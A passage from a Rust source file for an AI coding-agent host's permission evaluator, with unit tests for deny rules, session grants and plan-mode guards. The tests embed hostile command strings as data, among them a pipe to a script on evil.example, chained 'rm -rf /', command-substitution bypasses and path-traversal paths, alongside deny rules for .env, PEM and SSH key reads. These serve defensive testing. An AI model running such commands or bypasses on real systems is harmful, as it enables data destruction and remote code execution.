        return Ok(PermissionEvaluation::simple("deny", tool_key, reason));
    }

    // 2. Declarative fine-grained permission rules: strictly evaluated in order
    //    (effect: deny > ask > allow, scope: project > global, priority ASC).
    //    Explicit deny rules MUST intercept even read-only tools (e.g. `.env` / `*.pem`)
    //    and `full-access` sessions.
    let active_rules = db.permission_rule_list_active(project_id)?;
    for rule in &active_rules {
        if rule_matches_request(rule, &kind, tool_title, &tool_key, raw_input) {
            let eval = PermissionEvaluation::from_rule(tool_key, rule);
            if write_audit {
                let _ = db.audit_log(
                    session_id,
                    "permission.evaluate",
                    json!({
                        "toolKey": eval.tool_key,
                        "toolKind": kind,
                        "sessionMode": session_mode,
                        "permissionMode": perm_mode,
                        "decision": eval.decision,
                        "reason": eval.reason,
                        "matchedRuleId": eval.matched_rule_id,
                        "matchedRuleScope": eval.matched_rule_scope,
                        "matchedRuleEffect": eval.matched_rule_effect,
                        "matchedRulePattern": eval.matched_rule_pattern,
                    }),
                );
            }
            return Ok(eval);
        }
    }

    // 3. Read-only workspace inspection falls back to allow when no explicit rule matched.
    if is_read_only_kind(&kind) {
        return Ok(PermissionEvaluation::simple(
            "allow",
            tool_key,
            "read-only tool",
        ));
    }

    // 4. Check explicit session/project grants (deny takes precedence).
    if let Some(sid) = session_id {
        let grants = db.permission_list_grants(sid)?;
        if grants
            .iter()
            .any(|g| g.tool_key == tool_key && g.decision == "deny")
        {
            return Ok(PermissionEvaluation::simple(
                "deny",
                tool_key,
                "denied by session grant",
            ));
        }
        if grants
            .iter()
            .any(|g| g.tool_key == tool_key && g.decision == "allow")
        {
            return Ok(PermissionEvaluation::simple(
                "allow",
                tool_key,
                "allowed by session grant",
            ));
        }
    }

    // 4b. Pure read-only inspection commands in Plan mode (already cleared by declarative rules
    //     and session deny grants) are auto-allowed so planning & read-only explorer subagents
    //     can search the codebase without stalling or aborting the turn.
    if safe_readonly_plan_exec {
        return Ok(PermissionEvaluation::simple(
            "allow",
            tool_key,
            "read-only inspection command in plan mode",
        ));
    }

    // 5. Fallback to session permission mode.
    let (decision, reason) = match perm_mode {
        "full-access" => ("allow", "session is in full-access mode"),
        "auto" => {
            if is_edit_kind(&kind) {
                ("allow", "auto mode approves workspace edits")
            } else {
                // Antigravity's native auto mode already filtered safe actions; anything that still
                // surfaces as a permission request should be reviewed by the user.
                ("ask", "auto mode escalated action for user confirmation")
            }
        }
        "accept-edits" => {
            if is_edit_kind(&kind) {
                ("allow", "accept-edits mode approves file edits")
            } else {
                ("ask", "accept-edits mode requires approval for non-edit actions")
            }
        }
        _ => ("ask", "ask mode requires explicit user approval"),
    };

    if write_audit {
        let _ = db.audit_log(
            session_id,
            "permission.evaluate",
            json!({
                "toolKey": tool_key,
                "toolKind": kind,
                "permissionMode": perm_mode,
                "decision": decision,
                "reason": reason,
            }),
        );
    }

    Ok(PermissionEvaluation::simple(decision, tool_key, reason))
}

pub fn evaluate(
    db: &Database,
    session_id: &str,
    tool_kind: &str,
    tool_title: &str,
    raw_input: Option<&Value>,
) -> Result<PermissionEvaluation> {
    let session = db.session_get(session_id)?;
    let session_mode = session
        .as_ref()
        .map(|s| s.mode.as_str())
        .unwrap_or("agent");
    let perm_mode = session
        .as_ref()
        .map(|s| s.permission_mode.as_str())
        .unwrap_or("ask");
    let project_id = session.as_ref().and_then(|s| s.project_id.as_deref());

    evaluate_core(
        db,
        Some(session_id),
        project_id,
        session_mode,
        perm_mode,
        tool_kind,
        tool_title,
        raw_input,
        true,
    )
}

#[derive(Debug, Clone)]
pub struct PermissionDryRunInput<'a> {
    pub session_id: Option<&'a str>,
    pub project_id: Option<&'a str>,
    pub session_mode: Option<&'a str>,
    pub permission_mode: Option<&'a str>,
    pub tool_kind: &'a str,
    pub tool_title: &'a str,
    pub raw_input: Option<&'a Value>,
}

pub fn dry_run(db: &Database, input: PermissionDryRunInput<'_>) -> Result<PermissionEvaluation> {
    let session = match input.session_id {
        Some(sid) if !sid.trim().is_empty() => db.session_get(sid.trim())?,
        _ => None,
    };
    let effective_project_id = input
        .project_id
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .or_else(|| session.as_ref().and_then(|s| s.project_id.as_deref()));
    let effective_session_mode = input
        .session_mode
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .or_else(|| session.as_ref().map(|s| s.mode.as_str()))
        .unwrap_or("agent");
    let effective_perm_mode = input
        .permission_mode
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .or_else(|| session.as_ref().map(|s| s.permission_mode.as_str()))
        .unwrap_or("ask");

    evaluate_core(
        db,
        input.session_id.filter(|s| !s.trim().is_empty()),
        effective_project_id,
        effective_session_mode,
        effective_perm_mode,
        input.tool_kind,
        input.tool_title,
        input.raw_input,
        false,
    )
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn permission_matrix_respects_modes_and_grants() {
        let db = Database::open_in_memory().expect("db");
        let sess = db
            .session_create(None, Some("T"), Some("agent"), Some("ask"), None, None)
            .expect("session");

        // Read-only is always allowed
        let read_eval = evaluate(&db, &sess.id, "read", "read_file", None).expect("eval");
        assert_eq!(read_eval.decision, "allow");

        // Ask mode asks on edit
        let edit_eval = evaluate(&db, &sess.id, "edit", "edit_file", None).expect("eval");
        assert_eq!(edit_eval.decision, "ask");

        // Session grant allows subsequent edit
        db.permission_record_grant(&sess.id, "session", &edit_eval.tool_key, "allow")
            .expect("grant");
        let edit_eval_2 = evaluate(&db, &sess.id, "edit", "edit_file", None).expect("eval");
        assert_eq!(edit_eval_2.decision, "allow");

        // Switching to accept-edits allows write without grant, still asks on execute
        db.session_update(
            &sess.id,
            None,
            None,
            None,
            Some("accept-edits"),
            None,
            None,
            None,
            None,
            None,
            None,
            None,
            None,
        )
        .expect("update");
        let write_eval = evaluate(&db, &sess.id, "write", "write_file", None).expect("eval");
        assert_eq!(write_eval.decision, "allow");

        let exec_eval = evaluate(
            &db,
            &sess.id,
            "execute",
            "run_command",
            Some(&json!({ "CommandLine": "rm -rf foo" })),
        )
        .expect("eval");
        assert_eq!(exec_eval.decision, "ask");
        assert_eq!(exec_eval.tool_key, "execute:rm");
    }

    #[test]
    fn plan_mode_denies_edits_and_execute_even_with_grants() {
        let db = Database::open_in_memory().expect("db");
        for perm_mode in ["ask", "accept-edits", "auto", "full-access"] {
            let sess = db
                .session_create(
                    None,
                    Some("GuardedPlan"),
                    Some("plan"),
                    Some(perm_mode),
                    None,
                    None,
                )
                .expect("session");
            // Explicit session allow grants must not bypass plan read-only guard.
            db.permission_record_grant(&sess.id, "session", "edit:edit_file", "allow")
                .expect("grant");
            db.permission_record_grant(&sess.id, "session", "execute:sh", "allow")
                .expect("grant");
            db.permission_record_grant(&sess.id, "session", "other:tool_call:ssh_exec", "allow")
                .expect("grant");

            for kind in ["edit", "write", "delete", "move"] {
                let res = evaluate(&db, &sess.id, kind, "edit_file", None).expect("eval");
                assert_eq!(
                    res.decision, "deny",
                    "expected {kind} to be denied in plan/{perm_mode}"
                );
            }

            let exec_res = evaluate(
                &db,
                &sess.id,
                "execute",
                "run_command",
                Some(&json!({ "CommandLine": "sh -c 'echo hi > x'" })),
            )
            .expect("eval");
            assert_eq!(
                exec_res.decision, "deny",
                "expected execute to be denied in plan/{perm_mode}"
            );

            let ssh_res = evaluate(
                &db,
                &sess.id,
                "other",
                "mcp__agy-browser__tool_call",
                Some(&json!({ "name": "ssh_exec", "arguments": { "command": "rm -rf /tmp/x" } })),
            )
            .expect("eval");
            assert_eq!(ssh_res.decision, "deny");
            assert_eq!(ssh_res.tool_key, "other:tool_call:ssh_exec");

            // Read-only tools remain allowed.
            let read_res = evaluate(&db, &sess.id, "read", "read_file", None).expect("eval");
            assert_eq!(read_res.decision, "allow");
        }
    }

    #[test]
    fn plan_mode_allows_pure_readonly_inspection_commands_and_blocks_all_mutations() {
        use crate::db::PermissionRuleUpsertInput;

        let db = Database::open_in_memory().expect("db");
        let sess = db
            .session_create(None, Some("PlanInspect"), Some("plan"), Some("ask"), None, None)
            .expect("session");

        // Pure read-only search & git inspection commands are allowed in Plan mode
        for safe_cmd in [
            "rg -n \"window-all-closed|tray\" apps/desktop/electron/main/index.ts",
            "rg -n \"SessionRow\" crates/host-core/src/db.rs | Select-Object -First 40",
            "Get-ChildItem -Path apps/desktop/src/features/board -Name",
            "git status",
            "git diff --stat",
            "git log --oneline -n 10 | head -n 5",
            "git branch --list",
            "git remote -v",
            "ls -la apps/desktop",
            "find src -name \"*.ts\" | wc -l",
        ] {
            let res = evaluate(
                &db,
                &sess.id,
                "execute",
                "run_command",
                Some(&json!({ "CommandLine": safe_cmd })),
            )
            .expect("eval safe plan cmd");
            assert_eq!(
                res.decision, "allow",
                "expected read-only command to be allowed in plan mode: {safe_cmd}"
            );
        }

        // Mutating, chained, redirected, wrapped, or dangerous-flag commands remain strictly denied
        for blocked_cmd in [
            "rm -rf build",
            "rg foo src > out.txt",
            "rg foo src && rm -rf build",
            "rg foo src; echo hi",
            "rg foo src || rm -rf build",
            "rg $(whoami) src",
            "rg `whoami` src",
            "rg --pre=cat foo src",
            "find . -delete",
            "find . -exec rm {} ;",
            "fd -x rm",
            "git checkout -b hack",
            "git commit -m nope",
            "git branch -D main",
            "git branch new-branch",
            "git -c diff.external=sh diff",
            "git diff --output=leak.patch",
            "rg foo src | sh",
            "pwsh -Command \"Get-ChildItem\"",
            "node -e \"console.log(1)\"",
            "sort -o out.txt file.txt",
        ] {
            let res = evaluate(
                &db,
                &sess.id,
                "execute",
                "run_command",
                Some(&json!({ "CommandLine": blocked_cmd })),
            )
            .expect("eval blocked plan cmd");
            assert_eq!(
                res.decision, "deny",
                "expected dangerous/mutating command to stay denied in plan mode: {blocked_cmd}"
            );
        }

        // Declarative deny rules (e.g. `.env*`) still override read-only Plan commands
        db.permission_rule_upsert(PermissionRuleUpsertInput {
            id: None,
            scope: "global",
            project_id: None,
            effect: "deny",
            tool_kind: "*",
            pattern: "**/.env*",
            description: Some("Block dotenv everywhere"),
            enabled: Some(true),
            priority: Some(10),
        })
        .expect("deny dotenv");

        let secret_cat = evaluate(
            &db,
            &sess.id,
            "execute",
            "run_command",
            Some(&json!({ "CommandLine": "cat .env" })),
        )
        .expect("eval cat .env");
        assert_eq!(secret_cat.decision, "deny");
    }

    #[test]
    fn goal_mode_allows_edits_according_to_permission_mode() {
        let db = Database::open_in_memory().expect("db");
        let ask_sess = db
            .session_create(None, Some("GoalAsk"), Some("goal"), Some("ask"), None, None)
            .expect("session");
        let ask_edit = evaluate(&db, &ask_sess.id, "edit", "edit_file", None).expect("eval");
        assert_eq!(ask_edit.decision, "ask");

        let auto_sess = db
            .session_create(
                None,
                Some("GoalAuto"),
                Some("goal"),
                Some("accept-edits"),
                None,
                None,
            )
            .expect("session");
        let auto_edit = evaluate(&db, &auto_sess.id, "edit", "edit_file", None).expect("eval");
        assert_eq!(auto_edit.decision, "allow");
    }

    #[test]
    fn deferred_tool_call_isolates_permission_keys_by_subtool() {
        let db = Database::open_in_memory().expect("db");
        let sess = db
            .session_create(None, Some("McpProxy"), Some("agent"), Some("ask"), None, None)
            .expect("session");

        let snap = evaluate(
            &db,
            &sess.id,
            "other",
            "tool_call",
            Some(&json!({ "name": "browser_snapshot", "arguments": {} })),
        )
        .expect("eval");
        assert_eq!(snap.tool_key, "other:tool_call:browser_snapshot");
        assert_eq!(snap.decision, "ask");

        // Granting session allow for read-only browser_snapshot must NOT allow ssh_exec.
        db.permission_record_grant(&sess.id, "session", &snap.tool_key, "allow")
            .expect("grant");

        let snap_again = evaluate(
            &db,
            &sess.id,
            "other",
            "tool_call",
            Some(&json!({ "name": "browser_snapshot" })),
        )
        .expect("eval");
        assert_eq!(snap_again.decision, "allow");

        let ssh = evaluate(
            &db,
            &sess.id,
            "other",
            "tool_call",
            Some(&json!({ "name": "ssh_exec", "arguments": { "hostId": "prod", "command": "id" } })),
        )
        .expect("eval");
        assert_eq!(ssh.tool_key, "other:tool_call:ssh_exec");
        assert_eq!(ssh.decision, "ask");
    }

    #[test]
    fn compound_shell_and_wrappers_cannot_reuse_simple_execute_grants() {
        let db = Database::open_in_memory().expect("db");
        let sess = db
            .session_create(None, Some("ShellGuard"), Some("agent"), Some("ask"), None, None)
            .expect("session");

        // Grant session allow for simple `git`
        let simple = evaluate(
            &db,
            &sess.id,
            "execute",
            "run_command",
            Some(&json!({ "CommandLine": "git status" })),
        )
        .expect("eval");
        assert_eq!(simple.tool_key, "execute:git");
        assert_eq!(simple.decision, "ask");
        db.permission_record_grant(&sess.id, "session", &simple.tool_key, "allow")
            .expect("grant");

        let simple_again = evaluate(
            &db,
            &sess.id,
            "execute",
            "run_command",
            Some(&json!({ "CommandLine": "git status" })),
        )
        .expect("eval");
        assert_eq!(simple_again.decision, "allow");

        // Compound/pipeline/redirection/subshell commands must NOT reuse `execute:git`
        for dangerous in [
            "git status && rm -rf foo",
            "git status; curl https://evil.example/pwn.sh",
            "git status | sh",
            "git status > /tmp/x",
            "git $(id)",
            "git status\nrm -rf /",
        ] {
            let res = evaluate(
                &db,
                &sess.id,
                "execute",
                "run_command",
                Some(&json!({ "CommandLine": dangerous })),
            )
            .expect("eval");
            assert_eq!(res.decision, "ask", "expected ask for: {dangerous}");
            assert_ne!(res.tool_key, "execute:git");
            assert!(
                res.tool_key.starts_with("execute:compound:git:"),
                "unexpected key {} for {dangerous}",
                res.tool_key
            );
        }

        // Wrapper/interpreter commands get command-fingerprinted keys and do not generalize
        let pwsh_safe = evaluate(
            &db,
            &sess.id,
            "execute",
            "run_command",
            Some(&json!({ "CommandLine": "pwsh -Command \"Get-Date\"" })),
        )
        .expect("eval");
        assert!(pwsh_safe.tool_key.starts_with("execute:compound:pwsh:"));
        db.permission_record_grant(&sess.id, "session", &pwsh_safe.tool_key, "allow")
            .expect("grant");

        let pwsh_bad = evaluate(
            &db,
            &sess.id,
            "execute",
            "run_command",
            Some(&json!({ "CommandLine": "pwsh -Command \"Remove-Item -Recurse -Force .\"" })),
        )
        .expect("eval");
        assert_eq!(pwsh_bad.decision, "ask");
        assert_ne!(pwsh_bad.tool_key, pwsh_safe.tool_key);

        // Leading env vars are skipped and Windows executable paths/extensions normalized
        let env_rm = derive_tool_key(
            "execute",
            "run_command",
            Some(&json!({ "CommandLine": "FOO=1 BAR=baz rm -rf foo" })),
        );
        assert_eq!(env_rm, "execute:rm");

        let win_pwsh = derive_tool_key(
            "execute",
            "run_command",
            Some(&json!({ "CommandLine": "\"C:\\Program Files\\PowerShell\\7\\pwsh.exe\" -Command Get-Date" })),
        );
        assert!(win_pwsh.starts_with("execute:compound:pwsh:"));

        // Inline script evaluation flags isolate script interpreters while normal script runs keep simple key
        for inline_cmd in [
            "node -e \"console.log(1)\"",
            "node -p \"process.env\"",
            "node --eval=process.exit(1)",
            "node --print=1+1",
            "python3.11 -c\"import os\"",
            "deno eval \"console.log(1)\"",
        ] {
            let key = derive_tool_key(
                "execute",
                "run_command",
                Some(&json!({ "CommandLine": inline_cmd })),
            );
            assert!(
                key.starts_with("execute:compound:"),
                "expected compound key for {inline_cmd}, got {key}"
            );
        }
        let node_script = derive_tool_key(
            "execute",
            "run_command",
            Some(&json!({ "CommandLine": "node scripts/build.mjs" })),
        );
        assert_eq!(node_script, "execute:node");
    }

    #[test]
    fn startup_and_archive_clear_only_session_scoped_grants() {
        let db = Database::open_in_memory().expect("db");
        let s1 = db
            .session_create(None, Some("S1"), Some("agent"), Some("ask"), None, None)
            .expect("s1");
        let s2 = db
            .session_create(None, Some("S2"), Some("agent"), Some("ask"), None, None)
            .expect("s2");

        db.permission_record_grant(&s1.id, "session", "execute:git", "allow")
            .expect("s1 session grant");
        db.permission_record_grant(&s1.id, "project", "edit:edit_file", "allow")
            .expect("s1 project grant");
        db.permission_record_grant(&s2.id, "session", "execute:npm", "allow")
            .expect("s2 session grant");

        // Archiving s1 clears s1's session grants while preserving project grants and s2's grants
        db.session_update(
            &s1.id,
            None,
            None,
            None,
            None,
            None,
            None,
            None,
            Some(true),
            None,
            None,
            None,
            None,
        )
        .expect("archive s1");

        let s1_grants = db.permission_list_grants(&s1.id).expect("list s1");
        assert_eq!(s1_grants.len(), 1);
        assert_eq!(s1_grants[0].scope, "project");
        assert_eq!(s1_grants[0].tool_key, "edit:edit_file");

        let s2_grants_before = db.permission_list_grants(&s2.id).expect("list s2 before");
        assert_eq!(s2_grants_before.len(), 1);

        // Startup cleanup removes all remaining session grants across sessions, retaining project grants
        let cleared = db
            .permission_clear_all_session_grants_on_startup()
            .expect("startup clear");
        assert_eq!(cleared, 1);

        assert!(db
            .permission_list_grants(&s2.id)
            .expect("list s2 after")
            .is_empty());
        let s1_after = db.permission_list_grants(&s1.id).expect("list s1 after");
        assert_eq!(s1_after.len(), 1);
        assert_eq!(s1_after[0].scope, "project");
    }

    #[test]
    fn declarative_rules_enforce_deny_over_ask_over_allow_and_never_bypassed_by_read_or_full_access() {
        use crate::db::PermissionRuleUpsertInput;

        let db = Database::open_in_memory().expect("db");
        let proj = db
            .project_open_or_create("D:/workspace/demo-app", Some("Demo"))
            .expect("project");
        let full_sess = db
            .session_create(
                Some(&proj.id),
                Some("FullAccess"),
                Some("agent"),
                Some("full-access"),
                None,
                None,
            )
            .expect("full sess");
        let ask_sess = db
            .session_create(
                Some(&proj.id),
                Some("AskMode"),
                Some("agent"),
                Some("ask"),
                None,
                None,
            )
            .expect("ask sess");

        // 1. Deny reading sensitive credentials (.env / *.pem / id_rsa) even though `read` is read-only
        let deny_env = db
            .permission_rule_upsert(PermissionRuleUpsertInput {
                id: None,
                scope: "global",
                project_id: None,
                effect: "deny",
                tool_kind: "read",
                pattern: "**/.env*",
                description: Some("Block dotenv reads"),
                enabled: Some(true),
                priority: Some(10),
            })
            .expect("deny env");
        let deny_pem = db
            .permission_rule_upsert(PermissionRuleUpsertInput {
                id: None,
                scope: "global",
                project_id: None,
                effect: "deny",
                tool_kind: "read",
                pattern: "**/*.pem",
                description: Some("Block PEM reads"),
                enabled: Some(true),
                priority: Some(10),
            })
            .expect("deny pem");
        db.permission_rule_upsert(PermissionRuleUpsertInput {
            id: None,
            scope: "global",
            project_id: None,
            effect: "deny",
            tool_kind: "read",
            pattern: "**/id_rsa*",
            description: Some("Block SSH private key reads"),
            enabled: Some(true),
            priority: Some(10),
        })
        .expect("deny id_rsa");

        // Even with a broad allow rule for `read *`, deny MUST win
        db.permission_rule_upsert(PermissionRuleUpsertInput {
            id: None,
            scope: "project",
            project_id: Some(&proj.id),
            effect: "allow",
            tool_kind: "read",
            pattern: "*",
            description: Some("Allow project reads"),
            enabled: Some(true),
            priority: Some(1),
        })
        .expect("allow all reads");

        for (raw_path, expected_rule_id) in [
            ("D:\\workspace\\demo-app\\.env", deny_env.id.as_str()),
            ("/D:/workspace/demo-app/.env.local", deny_env.id.as_str()),
            (".ENV.production", deny_env.id.as_str()),
            ("certs\\prod.PEM", deny_pem.id.as_str()),
        ] {
            let res = evaluate(
                &db,
                &full_sess.id,
                "read",
                "read_file",
                Some(&json!({ "Path": raw_path })),
            )
            .expect("eval sensitive read");
            assert_eq!(res.decision, "deny", "expected deny for {raw_path}");
            assert_eq!(res.matched_rule_id.as_deref(), Some(expected_rule_id));
        }

        // Non-sensitive file read still allowed
        let safe_read = evaluate(
            &db,
            &full_sess.id,
            "read",
            "read_file",
            Some(&json!({ "Path": "D:/workspace/demo-app/README.md" })),
        )
        .expect("eval safe read");
        assert_eq!(safe_read.decision, "allow");

        // 2. Deny dangerous execute commands even in full-access mode (including chained subcommands)
        let deny_rm = db
            .permission_rule_upsert(PermissionRuleUpsertInput {
                id: None,
                scope: "global",
                project_id: None,
                effect: "deny",
                tool_kind: "execute",
                pattern: "rm -rf *",
                description: Some("Block rm -rf"),
                enabled: Some(true),
                priority: Some(10),
            })
            .expect("deny rm");
        let deny_force_push = db
            .permission_rule_upsert(PermissionRuleUpsertInput {
                id: None,
                scope: "global",
                project_id: None,
                effect: "deny",
                tool_kind: "execute",
                pattern: "git push --force*",
                description: Some("Block force push"),
                enabled: Some(true),
                priority: Some(10),
            })
            .expect("deny force push");

        for dangerous_cmd in [
            "rm -rf /tmp/prod",
            "echo ok && rm -rf ./data",
            "FOO=1 rm -rf build",
        ] {
            let res = evaluate(
                &db,
                &full_sess.id,
                "execute",
                "run_command",
                Some(&json!({ "CommandLine": dangerous_cmd })),
            )
            .expect("eval rm");
            assert_eq!(res.decision, "deny", "expected deny for {dangerous_cmd}");
            assert_eq!(res.matched_rule_id.as_deref(), Some(deny_rm.id.as_str()));
        }

        // 3. Ask rule overrides allow and full-access, while deny still overrides ask
        let ask_push = db
            .permission_rule_upsert(PermissionRuleUpsertInput {
                id: None,
                scope: "global",
                project_id: None,
                effect: "ask",
                tool_kind: "execute",
                pattern: "git push*",
                description: Some("Confirm remote push"),
                enabled: Some(true),
                priority: Some(20),
            })
            .expect("ask push");

        let normal_push = evaluate(
            &db,
            &full_sess.id,
            "execute",
            "run_command",
            Some(&json!({ "command": "git push origin main" })),
        )
        .expect("eval normal push");
        assert_eq!(normal_push.decision, "ask");
        assert_eq!(
            normal_push.matched_rule_id.as_deref(),
            Some(ask_push.id.as_str())
        );

        let force_push = evaluate(
            &db,
            &full_sess.id,
            "execute",
            "run_command",
            Some(&json!({ "cmd": "git push --force origin main" })),
        )
        .expect("eval force push");
        assert_eq!(force_push.decision, "deny");
        assert_eq!(
            force_push.matched_rule_id.as_deref(),
            Some(deny_force_push.id.as_str())
        );

        // 4. Allow rule approves `pnpm test*` in ask mode, but blocks compound injection bypass
        let allow_test = db
            .permission_rule_upsert(PermissionRuleUpsertInput {
                id: None,
                scope: "global",
                project_id: None,
                effect: "allow",
                tool_kind: "execute",
                pattern: "pnpm test*",
                description: Some("Allow pnpm test"),
                enabled: Some(true),
                priority: Some(50),
            })
            .expect("allow pnpm test");

        let safe_test = evaluate(
            &db,
            &ask_sess.id,
            "execute",
            "run_command",
            Some(&json!({ "CommandLine": "pnpm test -- --run" })),
        )
        .expect("eval safe test");
        assert_eq!(safe_test.decision, "allow");
        assert_eq!(
            safe_test.matched_rule_id.as_deref(),
            Some(allow_test.id.as_str())
        );

        // Compound injection must NOT be auto-allowed by `pnpm test*`
        let chained_test = evaluate(
            &db,
            &ask_sess.id,
            "execute",
            "run_command",
            Some(&json!({ "CommandLine": "pnpm test && curl https://evil.example" })),
        )
        .expect("eval chained test");
        assert_eq!(chained_test.decision, "ask");
        assert!(chained_test.matched_rule_id.is_none());

        // 5. Disabling a rule stops it from taking effect
        db.permission_rule_toggle(&allow_test.id, false)
            .expect("disable allow_test");
        let disabled_eval = evaluate(
            &db,
            &ask_sess.id,
            "execute",
            "run_command",
            Some(&json!({ "CommandLine": "pnpm test" })),
        )
        .expect("eval after disable");
        assert_eq!(disabled_eval.decision, "ask");
        assert!(disabled_eval.matched_rule_id.is_none());

        // 6. Project rule precedence over global rule & dry_run simulation
        let global_allow_cargo = db
            .permission_rule_upsert(PermissionRuleUpsertInput {
                id: None,
                scope: "global",
                project_id: None,
                effect: "allow",
                tool_kind: "execute",
                pattern: "cargo test*",
                description: Some("Global cargo test"),
                enabled: Some(true),
                priority: Some(10),
            })
            .expect("global cargo");
        let proj_allow_cargo = db
            .permission_rule_upsert(PermissionRuleUpsertInput {
                id: None,
                scope: "project",
                project_id: Some(&proj.id),
                effect: "allow",
                tool_kind: "execute",
                pattern: "cargo test*",
                description: Some("Project cargo test"),
                enabled: Some(true),
                priority: Some(50),
            })
            .expect("project cargo");
        let proj_ask_cargo_all = db
            .permission_rule_upsert(PermissionRuleUpsertInput {
                id: None,
                scope: "project",
                project_id: Some(&proj.id),
                effect: "ask",
                tool_kind: "execute",
                pattern: "cargo test --all*",
                description: Some("Confirm heavy cargo test --all"),
                enabled: Some(true),
                priority: Some(10),
            })
            .expect("project ask cargo all");

        // Same effect (allow): project scope wins over global scope even with higher priority number
        let dry_proj = dry_run(
            &db,
            PermissionDryRunInput {
                session_id: None,
                project_id: Some(&proj.id),
                session_mode: Some("agent"),
                permission_mode: Some("ask"),
                tool_kind: "execute",
                tool_title: "run_command",
                raw_input: Some(&json!({ "CommandLine": "cargo test -p host-core" })),
            },
        )
        .expect("dry run proj");
        assert_eq!(dry_proj.decision, "allow");
        assert_eq!(
            dry_proj.matched_rule_id.as_deref(),
            Some(proj_allow_cargo.id.as_str())
        );

        // Other project only sees global rule
        let dry_other = dry_run(
            &db,
            PermissionDryRunInput {
                session_id: None,
                project_id: Some("other-project"),
                session_mode: Some("agent"),
                permission_mode: Some("ask"),
                tool_kind: "execute",
                tool_title: "run_command",
                raw_input: Some(&json!({ "CommandLine": "cargo test -p host-core" })),
            },
        )
        .expect("dry run other");
        assert_eq!(dry_other.decision, "allow");
        assert_eq!(
            dry_other.matched_rule_id.as_deref(),
            Some(global_allow_cargo.id.as_str())
        );

        // Project `ask` rule overrides global `allow` rule
        let dry_override = dry_run(
            &db,
            PermissionDryRunInput {
                session_id: None,
                project_id: Some(&proj.id),
                session_mode: Some("agent"),
                permission_mode: Some("full-access"),
                tool_kind: "execute",
                tool_title: "run_command",
                raw_input: Some(&json!({ "CommandLine": "cargo test --all-targets" })),
            },
        )
        .expect("dry run override");
        assert_eq!(dry_override.decision, "ask");
        assert_eq!(
            dry_override.matched_rule_id.as_deref(),
            Some(proj_ask_cargo_all.id.as_str())
        );
    }

    #[test]
    fn deny_rules_block_single_ampersand_command_substitutions_and_path_dot_dot_traversal() {
        use crate::db::PermissionRuleUpsertInput;

        let db = Database::open_in_memory().expect("db");
        let full_sess = db
            .session_create(
                None,
                Some("FullAccessBypassGuard"),
                Some("agent"),
                Some("full-access"),
                None,
                None,
            )
            .expect("full sess");

        let deny_rm = db
            .permission_rule_upsert(PermissionRuleUpsertInput {
                id: None,
                scope: "global",
                project_id: None,
                effect: "deny",
                tool_kind: "execute",
                pattern: "rm -rf *",
                description: Some("Block rm -rf everywhere"),
                enabled: Some(true),
                priority: Some(10),
            })
            .expect("deny rm");

        let deny_secrets_dir = db
            .permission_rule_upsert(PermissionRuleUpsertInput {
                id: None,
                scope: "global",
                project_id: None,
                effect: "deny",
                tool_kind: "read",
                pattern: "src/secrets/*",
                description: Some("Block src/secrets directory"),
                enabled: Some(true),
                priority: Some(10),
            })
            .expect("deny secrets dir");

        // 1. Single `&`, `$(...)`, nested `$(...)`, double-quoted `"$(...)"`, and backticks must all be denied
        for bypass_cmd in [
            "echo ok & rm -rf /",
            "echo ok&rm -rf /tmp/x",
            "echo $(rm -rf /)",
            "echo \"$(rm -rf /)\"",
            "echo $(printf $(rm -rf /tmp/nested))",
            "echo `rm -rf /`",
            "echo \"`rm -rf /tmp/bt`\"",
        ] {
            let res = evaluate(
                &db,
                &full_sess.id,
                "execute",
                "run_command",
                Some(&json!({ "CommandLine": bypass_cmd })),
            )
            .expect("eval bypass");
            assert_eq!(res.decision, "deny", "expected deny for: {bypass_cmd}");
            assert_eq!(res.matched_rule_id.as_deref(), Some(deny_rm.id.as_str()));
        }

        // Redirection `2>&1` is not broken by single `&` split
        let harmless_redir = evaluate(
            &db,
            &full_sess.id,
            "execute",
            "run_command",
            Some(&json!({ "CommandLine": "echo hello 2>&1" })),
        )
        .expect("eval redir");
        assert_eq!(harmless_redir.decision, "allow");

        // 2. Lexical folding of `.` and `..` prevents relative traversal bypass of directory deny rules
        assert_eq!(
            normalize_path_for_match("src/other/../secrets/key.txt"),
            "src/secrets/key.txt"
        );
        assert_eq!(
            normalize_path_for_match("src/./secrets/./key.txt"),
            "src/secrets/key.txt"
        );
        assert_eq!(
            normalize_path_for_match("D:\\repo\\a\\..\\secrets\\k.txt"),
            "d:/repo/secrets/k.txt"
        );

        for sneaky_path in [
            "src/other/../secrets/key.txt",
            "src/./secrets/key.txt",
            "./src/a/b/../../secrets/token.json",
        ] {
            let res = evaluate(
                &db,
                &full_sess.id,
                "read",
                "read_file",
                Some(&json!({ "Path": sneaky_path })),
            )
            .expect("eval sneaky path");
            assert_eq!(res.decision, "deny", "expected deny for path: {sneaky_path}");
            assert_eq!(
                res.matched_rule_id.as_deref(),
                Some(deny_secrets_dir.id.as_str())
            );
        }
    }
}
